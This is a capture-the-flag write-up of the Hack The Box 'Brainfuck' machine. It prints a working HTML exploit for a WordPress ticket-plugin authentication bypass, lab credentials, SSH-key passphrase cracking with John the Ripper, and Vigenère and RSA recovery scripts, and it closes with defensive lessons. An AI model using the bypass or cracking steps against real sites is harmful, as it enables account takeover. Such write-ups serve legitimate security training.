# Brainfuck

![image.png](image.png)

# Table of Contents
- [Context](#context)
- [Scenario](#scenario)
- [Network Scan and Service Enumeration](#network-scan-and-service-enumeration)
  * [Web Server Enumeration](#web-server-enumeration)
- [Breakthrough 1 WordPress Admin Privilege Escalation](#breakthrough-1-wordpress-admin-privilege-escalation)
- [Breakthrough 2 Hardcoded POP3 Credentials](#breakthrough-2-hardcoded-pop3-credentials)
- [Breakthrough 3 Flarum Forum Credentials from Mailbox](#breakthrough-3-flarum-forum-credentials-from-mailbox)
- [Breakthrough 4 SSH Private Key Location via Vigenère Decoded Forum Thread](#breakthrough-4-ssh-private-key-location-via-vigen-re-decoded-forum-thread)
  * [Brute Forcing the Encrypted SSH Key and User Flag](#brute-forcing-the-encrypted-ssh-key-and-user-flag)
- [Breakthrough 5 RSA Root Flag Recovery via Leaked Debug Artifacts](#breakthrough-5-rsa-root-flag-recovery-via-leaked-debug-artifacts)
- [Patterns and Themes](#patterns-and-themes)
  * [Vigenère Key Recovery via Known Plaintext Crib Attack](#vigen-re-key-recovery-via-known-plaintext-crib-attack)
  * [RSA Plaintext Recovery via Leaked Debug Artifacts](#rsa-plaintext-recovery-via-leaked-debug-artifacts)
- [Attack Architecture](#attack-architecture)
- [Attack Chain](#attack-chain)
  * [Attack Tree](#attack-tree)
- [Artifacts](#artifacts)
- [Lab Insights](#lab-insights)

<small><i><a href='http://ecotrust-canada.github.io/markdown-toc/'>Table of contents generated with markdown-toc</a></i></small>


# Context

Lab link: [https://app.hackthebox.com/machines/Brainfuck](https://app.hackthebox.com/machines/Brainfuck)

Suggested tools: `wpscan`, `searchsploit`, `curl`, CyberChef, John the Ripper (`ssh2john`), custom Python (Vigenere crib + RSA decrypt scripts), browser DevTools

Tactics: Web App Exploitation, Credential Harvesting, Known-Plaintext Cryptanalysis, Offline Password Cracking, Insecure Direct Trust (client-supplied identity), Information Disclosure (debug artifacts)

# Scenario

Brainfuck, while not having any one step that is too difficult, requires many different steps and exploits to complete. A wide range of services, vulnerabilities and techniques are touched on, making this machine a great learning experience for many.

# Network Scan and Service Enumeration

Full TCP port scan with service/version detection and default NSE scripts identified five open ports: `22` (OpenSSH 7.2p2 Ubuntu), `25` (SMTP, no banner response to nmap probe), `110` (POP3, Dovecot), `143` (IMAP, Dovecot), and `443` (HTTPS, nginx 1.10.0 Ubuntu). The TLS certificate on `443` exposed two additional hostnames via Subject Alternative Name: `www.brainfuck.htb` and `sup3rs3cr3t.brainfuck.htb`, both added to `/etc/hosts` pointing at `10.129.228.97` to support name-based virtual host resolution.

```bash
$ nmap -sC -sV -p- brainfuck.htb -v -oN nmap.txt
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-02 11:01 -0500
NSE: Loaded 158 scripts for scanning.
Discovered open port 110/tcp on 10.129.228.97
Discovered open port 25/tcp on 10.129.228.97
Discovered open port 22/tcp on 10.129.228.97
Discovered open port 143/tcp on 10.129.228.97
Discovered open port 443/tcp on 10.129.228.97
PORT    STATE SERVICE  VERSION
22/tcp  open  ssh      OpenSSH 7.2p2 Ubuntu 4ubuntu2.1 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 94:d0:b3:34:e9:a5:37:c5:ac:b9:80:df:2a:54:a5:f0 (RSA)
|   256 6b:d5:dc:15:3a:66:7a:f4:19:91:5d:73:85:b2:4c:b2 (ECDSA)
|_  256 23:f5:a3:33:33:9d:76:d5:f2:ea:69:71:e3:4e:8e:02 (ED25519)
25/tcp  open  smtp?
|_smtp-commands: Couldn't establish connection on port 25
110/tcp open  pop3     Dovecot pop3d
|_pop3-capabilities: AUTH-RESP-CODE SASL(PLAIN) RESP-CODES UIDL PIPELINING USER CAPA TOP
143/tcp open  imap     Dovecot imapd
|_imap-capabilities: more OK ID have SASL-IR LITERAL+ IDLE post-login listed LOGIN-REFERRALS ENABLE Pre-login AUTH=PLAINA0001 IMAP4rev1 capabilities
443/tcp open  ssl/http nginx 1.10.0 (Ubuntu)
| tls-nextprotoneg: 
|_  http/1.1
|_ssl-date: TLS randomness does not represent time
|_http-title: 400 The plain HTTP request was sent to HTTPS port
| http-methods: 
|_  Supported Methods: GET HEAD POST
|_http-server-header: nginx/1.10.0 (Ubuntu)
| ssl-cert: Subject: commonName=brainfuck.htb/organizationName=Brainfuck Ltd./stateOrProvinceName=Attica/countryName=GR
| Subject Alternative Name: DNS:www.brainfuck.htb, DNS:sup3rs3cr3t.brainfuck.htb
| Issuer: commonName=brainfuck.htb/organizationName=Brainfuck Ltd./stateOrProvinceName=Attica/countryName=GR
| Public Key type: rsa
| Public Key bits: 3072
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2017-04-13T11:19:29
| Not valid after:  2027-04-11T11:19:29
| MD5:     cbf1 6899 96aa f7a0 0565 0fc0 9491 7f20
| SHA-1:   f448 e798 a817 5580 879c 8fb8 ef0e 2d3d c656 cb66
|_SHA-256: 1a30 4416 8454 2739 e47a 6c1e a1f2 2e08 61a6 04d7 9a2c c6b5 d1a5 1b3c 0f8b 24de
| tls-alpn: 
|_  http/1.1
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

## Web Server Enumeration

Both vhosts return HTTP 200 on nginx 1.10.0. `brainfuck.htb` responds with a `rest_route` link header confirming a WordPress REST API endpoint. `sup3rs3cr3t.brainfuck.htb` returns a Flarum session cookie and CSRF token, confirming the forum backend. Manual page review identified WordPress 4.7.3 on the main site (theme `proficient`, child of `specia`; plugin `wp-support-plus-responsive-ticket-system` v7.1.3; contact `orestis@brainfuck.htb`; login at `/wp-login.php`), and a Flarum instance titled "Super Secret Forum" on the subdomain, with a visible "Key" discussion (id 3, 5 comments) and `allowSignUp: true`.

```bash
$ curl -sk https://brainfuck.htb/ -I        
HTTP/1.1 200 OK
Server: nginx/1.10.0 (Ubuntu)
Date: Wed, 02 Dec 2026 16:19:46 GMT
Content-Type: text/html; charset=UTF-8
Connection: keep-alive
Link: <https://brainfuck.htb/?rest_route=/>; rel="https://api.w.org/"

$ curl -sk https://sup3rs3cr3t.brainfuck.htb/ -I
HTTP/1.1 200 OK
Server: nginx/1.10.0 (Ubuntu)
Date: Wed, 02 Dec 2026 16:21:13 GMT
Content-Type: text/html; charset=UTF-8
Content-Length: 6741
Connection: keep-alive
X-CSRF-Token: IYyBS2auXrf6HCflgTQflXovEeIFI0az39FEzHp5
Set-Cookie: flarum_session=bhgpg8eodvrlil4tves7ir9cq0; Path=/; HttpOnly
```

![image.png](image%201.png)

# Breakthrough 1 WordPress Admin Privilege Escalation

The plugin `wp-support-plus-responsive-ticket-system` v7.1.3 registers an AJAX action `loginGuestFacebook`, intended as a guest social-login convenience for the ticket system, but it trusts the client-supplied `username` field as proof of identity without validating any real Facebook OAuth token. POSTing `action=loginGuestFacebook` with `username=admin` and `email=orestis@brainfuck.htb` to `/wp-admin/admin-ajax.php` returns valid `wordpress_logged_in_*` and `wordpress_sec_*` session cookies for the `admin` account, confirmed by loading `/wp-admin/profile.php` in-browser and seeing the authenticated admin profile page (username `admin`, email `orestis@brainfuck.htb`).

```bash
# Vuln 41006 in Searchsploit
$ cat exp.html 
<form method="post" action="https://brainfuck.htb/wp-admin/admin-ajax.php">
        Username: <input type="text" name="username" value="admin">
        <input type="hidden" name="email" value="orestis@brainfuck.htb">
        <input type="hidden" name="action" value="loginGuestFacebook">
        <input type="submit" value="Login">
</form>
$ python3 -m http.server 8000
127.0.0.1 - - [02/Dec/2026 13:21:55] "GET /exp.html HTTP/1.1" 200 -
```

![image.png](image%202.png)

![image.png](image%203.png)

![image.png](image%204.png)

# Breakthrough 2 Hardcoded POP3 Credentials

The Easy WP SMTP plugin's settings page (accessible via the authenticated `admin` session from Breakthrough 1) stores the mail server credentials for user `orestis` with the password masked only client-side as an `input type="password"` field. Changing the field type to `text` via browser DevTools revealed the plaintext value directly in the DOM. SSH login with these credentials was rejected with "permission denied, publickey" (key-only auth, not a wrong-password signal), but the same credentials authenticated successfully against the box's own POP3 service, confirming mailbox access for `orestis` with two messages waiting.

```bash
# Dev tools Inspector on the hardcode SMTP password on WP admin dashboard
<input type="password" name="swpsmtp_smtp_password" value="kHGuERB29DNiNE">

# SSH denied due to public key needed, logged in to POP3
$ curl -k "pop3://brainfuck.htb" --user orestis:kHGuERB29DNiNE
1 977
2 514
```

![image.png](image%205.png)

# Breakthrough 3 Flarum Forum Credentials from Mailbox

Retrieving both POP3 messages for `orestis` revealed a WordPress install notification and, more importantly, a direct email from `root@brainfuck.htb` titled "Forum Access Details" containing plaintext Flarum credentials for `sup3rs3cr3t.brainfuck.htb`: username `orestis`, password `kIEnnfEKJ#9UmdO`. This closes the loop on the Flarum "Key" discussion identified during initial recon.

```bash
$ curl -k "pop3://brainfuck.htb/1" --user orestis:kHGuERB29DNiNE
Return-Path: <www-data@brainfuck.htb>
X-Original-To: orestis@brainfuck.htb
Delivered-To: orestis@brainfuck.htb
Received: by brainfuck (Postfix, from userid 33)
        id 7150023B32; Mon, 17 Apr 2017 20:15:40 +0300 (EEST)
To: orestis@brainfuck.htb
Subject: New WordPress Site
X-PHP-Originating-Script: 33:class-phpmailer.php
Date: Mon, 17 Apr 2017 17:15:40 +0000
From: WordPress <wordpress@brainfuck.htb>
Message-ID: <00edcd034a67f3b0b6b43bab82b0f872@brainfuck.htb>
X-Mailer: PHPMailer 5.2.22 (https://github.com/PHPMailer/PHPMailer)
MIME-Version: 1.0
Content-Type: text/plain; charset=UTF-8

Your new WordPress site has been successfully set up at:

https://brainfuck.htb

You can log in to the administrator account with the following information:

Username: admin
Password: The password you chose during the install.
Log in here: https://brainfuck.htb/wp-login.php

We hope you enjoy your new site. Thanks!

--The WordPress Team
https://wordpress.org/
                                                                                                                                        
$ curl -k "pop3://brainfuck.htb/2" --user orestis:kHGuERB29DNiNE
Return-Path: <root@brainfuck.htb>
X-Original-To: orestis
Delivered-To: orestis@brainfuck.htb
Received: by brainfuck (Postfix, from userid 0)
        id 4227420AEB; Sat, 29 Apr 2017 13:12:06 +0300 (EEST)
To: orestis@brainfuck.htb
Subject: Forum Access Details
Message-Id: <20170429101206.4227420AEB@brainfuck>
Date: Sat, 29 Apr 2017 13:12:06 +0300 (EEST)
From: root@brainfuck.htb (root)

Hi there, your credentials for our "secret" forum are below :)

username: orestis
password: kIEnnfEKJ#9UmdO

Regards
```

# Breakthrough 4 SSH Private Key Location via Vigenère Decoded Forum Thread

Discussion 2 ("ssh-access") on the Flarum forum revealed that SSH was hardened to key-only authentication after `orestis` lost his password, and `admin` refused to paste the replacement private key in the open forum, instead opening the "Key" discussion (id 3) as an encrypted channel. That thread's posts were ciphertext. Using the forum signature "Orestis - Hacking for fun and profit" as a known-plaintext crib against its ciphertext counterpart ("Wejmvse - Fbtkqal zqb rso rnl cwihsf"), the recovered key stream cycled every 11 letters and rearranged into the anagram `fuckmybrain`, fitting the box's theme. Decoding the thread's embedded link with this Vigenere key resolved to a direct download path for `orestis`'s SSH private key.

```bash
Known-plaintext crib:
cipher: Wejmvse - Fbtkqal zqb rso rnl cwihsf
plain:  Orestis - Hacking for fun and profit
derived key cycle: i n f u c k m y b r a (rotation of "fuckmybrain")

Decoded URL:
https://brainfuck.htb/8ba5aa10e915218697d1c658cdee0bb8/orestis/id_rsa

$ curl -sk https://brainfuck.htb/8ba5aa10e915218697d1c658cdee0bb8/orestis/id_rsa -o id_rsa
                                                                                                                                        
$ file id_rsa              
id_rsa: PEM RSA private key
                                                                                                                                        
$ chmod 600 id_rsa       
```

![image.png](image%206.png)

![image.png](image%207.png)

## Brute Forcing the Encrypted SSH Key and User Flag

The recovered `id_rsa` private key for `orestis` is passphrase-protected. Converting it with `ssh2john` and cracking the resulting hash against `rockyou.txt` with John the Ripper recovered the passphrase instantly: `3poulakia!`.

```python
$ ssh2john id_rsa > id_rsa.hash
                                                                                                                                        
$ john --wordlist=/usr/share/wordlists/rockyou.txt id_rsa.hash
Using default input encoding: UTF-8
Loaded 1 password hash (SSH, SSH private key [MD5/bcrypt-pbkdf/[3]DES/AES 32/64])
Cost 1 (KDF/cipher [0:MD5/AES 1:MD5/[3]DES 2:bcrypt-pbkdf/AES]) is 0 for all loaded hashes
Cost 2 (iteration count) is 1 for all loaded hashes
Will run 4 OpenMP threads
Press 'q' or Ctrl-C to abort, 'h' for help, almost any other key for status
3poulakia!       (id_rsa)     
1g 0:00:00:00 DONE (2026-12-02 14:16) 1.250g/s 15578Kp/s 15578Kc/s 15578KC/s 3ppbyk3y..3poorfolks
Use the "--show" option to display all of the cracked passwords reliably
Session completed

$ ssh -i id_rsa orestis@brainfuck.htb
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
Enter passphrase for key 'id_rsa': 
Welcome to Ubuntu 16.04.2 LTS (GNU/Linux 4.4.0-75-generic x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/advantage

0 packages can be updated.
0 updates are security updates.

You have mail.
Last login: Wed Dec  2 21:16:40 2026 from 10.10.17.7
orestis@brainfuck:~$ cat /home/orestis/user.txt 
[REDACTED] 
```

# Breakthrough 5 RSA Root Flag Recovery via Leaked Debug Artifacts

`orestis`'s home directory contained `encrypt.sage`, a SageMath script that RSA-encrypted `/root/root.txt` directly (1024-bit modulus) and wrote the ciphertext to `output.txt`, but also wrote the two secret primes `p`, `q`, and the public exponent `e` to `debug.txt` in plaintext on the same filesystem. Since `p` and `q` are the values RSA's entire security model assumes are unrecoverable from the public modulus alone, having them directly eliminates the need to factor anything. The private exponent `d` was derived as `d = e⁻¹ mod (p-1)(q-1)`, and the ciphertext `c` from `output.txt` was decrypted as `m = c^d mod n`, recovering the root flag directly. No root shell or privilege escalation to UID 0 was ever obtained; the flag was recovered purely via cryptographic side-channel.

```python
$ cat output.txt debug.txt
Encrypted Password: 4464191482107407193029781458985174670059347077041711180464892001839630524695...
7493025776465062819629921475535241674460826792785520881387158343265274170009...
7020854527787566735458858381555452648322845008266612906844847937070333480373...
3080200791795250842279286902168919392748501633271362252702521910515425447234...

$ python3 rsa_decrypt.py
root.txt: [REDACTED]
```

# Patterns and Themes

## Vigenère Key Recovery via Known Plaintext Crib Attack

Vigenère encryption XORs each plaintext letter against a repeating key letter (mod 26). If you know what a portion of the plaintext says — a username, a header, a known phrase — you can reverse that math letter-by-letter to recover the key stream. Because the key repeats, the stream repeats too, and the repeating block is your key. The only wrinkle: if your crib doesn't start at the very first letter of the ciphertext, you get a rotated copy of the key — so the script tries all rotations and lets readable output identify the correct one.

**Script:** `vigenere_crib.py` — takes ciphertext, known plaintext (same length, letter-aligned), and optional extra ciphertext to validate against. Derives key stream, detects repeating cycle, prints all key rotations decrypted against the extra ciphertext.

**Usage:**

```bash
python3 vigenere_crib.py "<ciphertext>" "<known_plaintext>" "<extra_ciphertext>"
```

**Live example:** Email signature `"Orestis - Hacking for fun and profit"` aligned against its encrypted form recovered key `fuckmybrain` (rotation of detected cycle `infuckmybra`), which then decrypted a Vigenère-encoded URL to `https://brainfuck.htb/...` containing an RSA private key.

```python
# vigenere_crib.py

#!/usr/bin/env python3
"""
Vigenere known-plaintext (crib) key recovery.

Usage:
    python3 vigenere_crib.py "<ciphertext>" "<known_plaintext>" [extra_ciphertext_to_test]

Only alphabetic characters are compared; everything else (spaces, digits,
punctuation) is skipped and does not consume a key position.

If a third argument is given, every rotation of the detected repeating key
is used to decrypt it, so you can pick the rotation that produces readable
output (Vigenere key recovery from a mid-stream crib is rotation-ambiguous).
"""
import sys

def letter_index(c):
    return ord(c.lower()) - ord('a')

def index_letter(i):
    return chr((i % 26) + ord('a'))

def vigenere_decrypt(ciphertext, key):
    key = [letter_index(k) for k in key]
    out = []
    ki = 0
    for c in ciphertext:
        if c.isalpha():
            k = key[ki % len(key)]
            p = (letter_index(c) - k) % 26
            letter = index_letter(p)
            out.append(letter.upper() if c.isupper() else letter)
            ki += 1
        else:
            out.append(c)
    return ''.join(out)

def derive_key_stream(ciphertext, plaintext):
    cipher_letters = [c for c in ciphertext if c.isalpha()]
    plain_letters = [c for c in plaintext if c.isalpha()]

    if len(cipher_letters) != len(plain_letters):
        print(f"[!] Letter count mismatch: cipher={len(cipher_letters)} "
              f"plain={len(plain_letters)}. Crib must align exactly.")
        sys.exit(1)

    key_stream = []
    for c, p in zip(cipher_letters, plain_letters):
        k = (letter_index(c) - letter_index(p)) % 26
        key_stream.append(index_letter(k))
    return key_stream

def find_repeating_key(key_stream):
    n = len(key_stream)
    for length in range(1, n // 2 + 1):
        candidate = key_stream[:length]
        if all(key_stream[i] == candidate[i % length] for i in range(n)):
            return ''.join(candidate)
    return None

def main():
    if len(sys.argv) not in (3, 4):
        print(f"Usage: {sys.argv[0]} <ciphertext> <known_plaintext> [extra_ciphertext_to_test]")
        sys.exit(1)

    ciphertext, plaintext = sys.argv[1], sys.argv[2]
    extra = sys.argv[3] if len(sys.argv) == 4 else None

    key_stream = derive_key_stream(ciphertext, plaintext)

    print("[*] Derived key-letter stream:")
    print(''.join(key_stream))

    key = find_repeating_key(key_stream)
    if not key:
        print("[!] No clean repeating cycle found in this crib length.")
        print("    Try a longer known-plaintext fragment.")
        return

    print(f"[+] Detected repeating key (length {len(key)}): {key}")

    if extra:
        print("\n[*] Trying all rotations against extra ciphertext:")
        for i in range(len(key)):
            rotation = key[i:] + key[:i]
            decoded = vigenere_decrypt(extra, rotation)
            print(f"    key={rotation:<{len(key)}}  -> {decoded}")

if __name__ == "__main__":
    main()
```

## RSA Plaintext Recovery via Leaked Debug Artifacts

RSA security rests entirely on one assumption — that an attacker knows only the public key (`n`, `e`) and cannot factor `n` back into its two primes `p` and `q`. With a proper 1024-bit modulus that factoring is computationally infeasible. But if a debug artifact exposes `p` and `q` directly, there's nothing to factor — the attacker reconstructs the private exponent `d` trivially via `d = e⁻¹ mod φ(n)` and decrypts any ciphertext produced with that key. The cryptography itself is sound; the exposure is entirely operational.

**Observed:** `encrypt.sage` encrypted `root.txt` using standard 1024-bit RSA and wrote the ciphertext to `output.txt` — but also wrote `p`, `q`, and `e` to `debug.txt` on the same filesystem. With all three values in hand, full private key reconstruction and decryption is a four-line script.

**Conditions:**

| # | Condition | Side | Check Command | Pass Signal |
| --- | --- | --- | --- | --- |
| 1 | Debug artifact exposing RSA primes accessible on target | Target | `find / -name "debug.txt" 2>/dev/null` or check same directory as ciphertext | File readable, contains `p`/`q`/`e` |
| 2 | Ciphertext file accessible | Target | `cat output.txt` | Encrypted value `c` present |
| 3 | Private key reconstructed and plaintext recovered | Attacker | `d = pow(e,-1,(p-1)*(q-1)); m = pow(c,d,n)` | Readable plaintext decoded from `m` |

Scoring: Conditions 1-2 fully target-side — PARTIAL on those alone; VIABLE immediately once both files are readable, no attacker infrastructure needed.

**Key insight:** A 1024-bit RSA modulus is unbreakable without the primes. The same primes written to a debug file on the same host collapse the entire scheme in seconds. The vulnerability class is credential/key material left in debug output — identical root cause to hardcoded keys, cleartext config secrets, and leftover `.env` files.

**Defsec:** Never write cryptographic key material to debug logs, temp files, or any file accessible outside the encryption process itself; audit for `debug`/`log`/`tmp` files in directories containing encrypted output; treat any file containing prime factors or private exponents as equivalent in sensitivity to the plaintext they protect.

```python
# encrypt.sage leaks p, q and e
# p and q — the two secret prime factors of n; RSA's entire security model assumes these are unrecoverable from n alone
# e — the public exponent (this is normally public anyway, but here it's randomly chosen from φ(n) rather than a standard value like 65537, so it's not guessable without the debug file)
nbits = 1024

password = open("/root/root.txt").read().strip()
enc_pass = open("output.txt","w")
debug = open("debug.txt","w")
m = Integer(int(password.encode('hex'),16))

p = random_prime(2^floor(nbits/2)-1, lbound=2^floor(nbits/2-1), proof=False)
q = random_prime(2^floor(nbits/2)-1, lbound=2^floor(nbits/2-1), proof=False)
n = p*q
phi = (p-1)*(q-1)
e = ZZ.random_element(phi)
while gcd(e, phi) != 1:
    e = ZZ.random_element(phi)

c = pow(m, e, n)
enc_pass.write('Encrypted Password: '+str(c)+'\n')
debug.write(str(p)+'\n')
debug.write(str(q)+'\n')
debug.write(str(e)+'\n')
```

```python
# rsa_decrypt.py 
from Crypto.Util.number import long_to_bytes, inverse

p = 7493025776465062819629921475535241674460826792785520881387158343265274170009282504884941039852933109163193651830303308312565580445669284847225535166520307
q = 7020854527787566735458858381555452648322845008266612906844847937070333480373963284146649074252278753696897245898433245929775591091774274652021374143174079
e = 30802007917952508422792869021689193927485016332713622527025219105154254472344627284947779726280995431947454292782426313255523137610532323813714483639434257536830062768286377920010841850346837238015571464755074669373110411870331706974573498912126641409821855678581804467608824177508976254759319210955977053997
c = 44641914821074071930297814589851746700593470770417111804648920018396305246956127337150936081144106405284134845851392541080862652386840869768622438038690803472550278042463029816028777378141217023336710545449512973950591755053735796799773369044083673911035030605581144977552865771395578778515514288930832915182

n = p * q
phi_n = (p - 1) * (q - 1)
d = inverse(e, phi_n)

m = pow(c, d, n)
print(long_to_bytes(m).decode())
```

# Attack Architecture

```mermaid
flowchart TD
    %% Main path (systems / loot)
    A[Kali attacker box] --> B[brainfuck.htb]
    B --> C[www.brainfuck.htb - WordPress 4.7.3]
    C --> E[admin session - WP dashboard]
    E --> F[orestis - SMTP/POP3 creds]
    F --> G[orestis mailbox - 2 messages]
    G --> H[orestis - Flarum forum access]
    H --> I[id_rsa download URL]
    I --> J[orestis - SSH access]
    J --> K[user.txt]
    K --> L[debug.txt leaked p/q/e]
    L --> M[root.txt - RSA decrypted]

    %% Techniques on the side
    B -.-> T1[nmap full port scan + TLS SAN discovery]
    C -.-> T2[wp-support-plus-responsive-ticket-system v7.1.3]
    E -.-> T3[loginGuestFacebook auth bypass - CWE-290]
    F -.-> T4[Easy WP SMTP password field type=text in DevTools]
    G -.-> T5[POP3 plaintext auth, SSH pubkey-only so POP3 pivot instead]
    H -.-> T6[Forum Access Details email - root to orestis]
    I -.-> T7[Vigenere crib attack - key fuckmybrain]
    J -.-> T8[ssh2john + john rockyou - passphrase 3poulakia!]
    L -.-> T9[encrypt.sage leaks p/q/e to debug.txt]
    M -.-> T10[d = e^-1 mod phi, m = c^d mod n - no root shell needed]

    %% Colors
    style A fill:#1e3a5f,stroke:#4a6fa5,color:#fff
    style B fill:#1e3a5f,stroke:#4a6fa5,color:#fff
    style C fill:#1e3a5f,stroke:#4a6fa5,color:#fff
    style E fill:#2d6a4f,stroke:#40916c,color:#fff
    style F fill:#2d6a4f,stroke:#40916c,color:#fff
    style G fill:#2d6a4f,stroke:#40916c,color:#fff
    style H fill:#2d6a4f,stroke:#40916c,color:#fff
    style I fill:#2d6a4f,stroke:#40916c,color:#fff
    style J fill:#1e3a5f,stroke:#4a6fa5,color:#fff
    style K fill:#2d6a4f,stroke:#40916c,color:#fff
    style L fill:#2d6a4f,stroke:#40916c,color:#fff
    style M fill:#2d6a4f,stroke:#40916c,color:#fff

    style T1 fill:#5c1a1a,stroke:#c1121f,color:#fff
    style T2 fill:#5c1a1a,stroke:#c1121f,color:#fff
    style T3 fill:#5c1a1a,stroke:#c1121f,color:#fff
    style T4 fill:#5c1a1a,stroke:#c1121f,color:#fff
    style T5 fill:#5c1a1a,stroke:#c1121f,color:#fff
    style T6 fill:#5c1a1a,stroke:#c1121f,color:#fff
    style T7 fill:#5c1a1a,stroke:#c1121f,color:#fff
    style T8 fill:#5c1a1a,stroke:#c1121f,color:#fff
    style T9 fill:#5c1a1a,stroke:#c1121f,color:#fff
    style T10 fill:#5c1a1a,stroke:#c1121f,color:#fff

```

# Attack Chain

| Time (UTC) | Stage | Detail | MITRE |
| --- | --- | --- | --- |
| 2026-12-02 16:19 | Reconnaissance | Full TCP port scan + TLS SAN cert discovery reveals `www.brainfuck.htb` and `sup3rs3cr3t.brainfuck.htb` vhosts | T1595 |
| 2026-12-02 16:47 | Initial Access | `loginGuestFacebook` AJAX action in `wp-support-plus-responsive-ticket-system` v7.1.3 trusts client-supplied `username` with no OAuth validation; authenticates as WP `admin` | T1190 |
| 2026-12-02 18:14 | Credential Access | Easy WP SMTP plugin settings page leaks `orestis` mail credentials, password field type changed via DevTools | T1552.001 |
| 2026-12-02 (unlogged) | Collection | POP3 mailbox access for `orestis`; email from `root@brainfuck.htb` leaks Flarum forum credentials | T1114 |
| 2026-12-02 (unlogged) | Credential Access | Vigenere cipher on Flarum "Key" discussion solved via known-plaintext crib (key `fuckmybrain`), revealing `id_rsa` download URL | T1552 |
| 2026-12-02 (unlogged) | Credential Access | `ssh2john` + `john`/rockyou cracks `id_rsa` passphrase `3poulakia!` | T1110.002 |
| 2026-12-02 21:16 | Initial Access | SSH login as `orestis` using decrypted private key; `user.txt` captured | T1021.004 |
| 2026-12-02 (unlogged) | Credential Access | `debug.txt` leaks RSA primes `p`/`q` and exponent `e` for `encrypt.sage`'s encryption of `root.txt` | T1552.001 |
| 2026-12-02 (unlogged) | Collection | Private exponent `d` derived and `output.txt` ciphertext decrypted directly to `root.txt` plaintext, no root shell obtained | T1552.001 |

## Attack Tree

```bash
HTB Brainfuck (brainfuck.htb)
│
├── 443 -- WordPress 4.7.3 (www.brainfuck.htb)
│   └── wp-support-plus-responsive-ticket-system v7.1.3
│       └── loginGuestFacebook auth bypass (username=admin)
│           └── WP admin session
│               └── Easy WP SMTP plugin settings
│                   └── orestis SMTP/POP3 creds (DevTools reveal)
│                       └── POP3 mailbox access
│                           └── root's email -> Flarum creds
│                               └── sup3rs3cr3t.brainfuck.htb login
│                                   └── "Key" discussion (Vigenere cipher, key fuckmybrain)
│                                       └── id_rsa download URL
│                                           └── ssh2john + john (rockyou) -> passphrase 3poulakia!
│                                               └── shell as orestis
│                                                   │
│                                                   ├── /home/orestis/user.txt
│                                                   │   └── [USER FLAG]
│                                                   │
│                                                   └── debug.txt (leaked RSA p/q/e)
│                                                       └── d = e^-1 mod phi(n); m = c^d mod n
│                                                           └── [ROOT FLAG] (crypto recovery, no root shell)
```

# Artifacts

| Category | Type | Value |
| --- | --- | --- |
| Discovery | Vhosts (TLS SAN) | `www.brainfuck.htb`, `sup3rs3cr3t.brainfuck.htb` |
| Vulnerability | Plugin | `wp-support-plus-responsive-ticket-system` v7.1.3 |
|  | AJAX auth bypass action | `loginGuestFacebook` |
| Credential Access | WP admin session | username `admin`, no password required |
|  | SMTP/POP3 credentials | `orestis` : `kHGuERB29DNiNE` |
|  | Flarum forum credentials | `orestis` : `kIEnnfEKJ#9UmdO` |
|  | SSH key passphrase | `3poulakia!` |
| Discovery | Mailbox sender | `root@brainfuck.htb` |
| Cryptography | Vigenere key | `fuckmybrain` |
|  | id_rsa download path | `/8ba5aa10e915218697d1c658cdee0bb8/orestis/id_rsa` |
| Privilege Escalation | Leaked RSA debug file | `debug.txt` (p, q, e) |
|  | Ciphertext file | `output.txt` |
| Flags | User | `[REDACTED]` |
|  | Root | `[REDACTED]` |

# Lab Insights

1. A "social login" convenience feature is only as trustworthy as its server-side verification, and skipping that verification collapses the entire authentication model. WordPress's `wp-support-plus-responsive-ticket-system` plugin implemented a guest Facebook login that accepted a client-supplied `username` as proof of identity without ever validating a real OAuth token, letting any unauthenticated visitor request a session for the `admin` account by name alone. This is the same failure class as trusting client-supplied role/ID parameters: authentication must be anchored to something the server independently verifies, never to a value the client simply asserts (T1190).
2. Client-side masking of a password field is not a security control, it is only a UI convenience, and any value rendered into the DOM is recoverable by anyone with access to view it. The Easy WP SMTP plugin displayed the `orestis` mail password behind dots in an `input type="password"` field, but the literal value sat unencrypted in the page's HTML, trivially revealed by editing the field's type in browser DevTools. Secrets must never be sent to the client in a recoverable form merely because the UI happens to obscure them visually (T1552.001).
3. Reused credentials and credentials shared over plaintext channels compound a single compromise into several additional footholds. The `orestis` mailbox credentials harvested from WordPress directly granted POP3 access, and the mail contents themselves (a plaintext password email from `root@brainfuck.htb`) handed over Flarum forum credentials for the same user, demonstrating how one leaked secret cascades into unrelated systems whenever the same identity and plaintext channels are reused across services (T1552).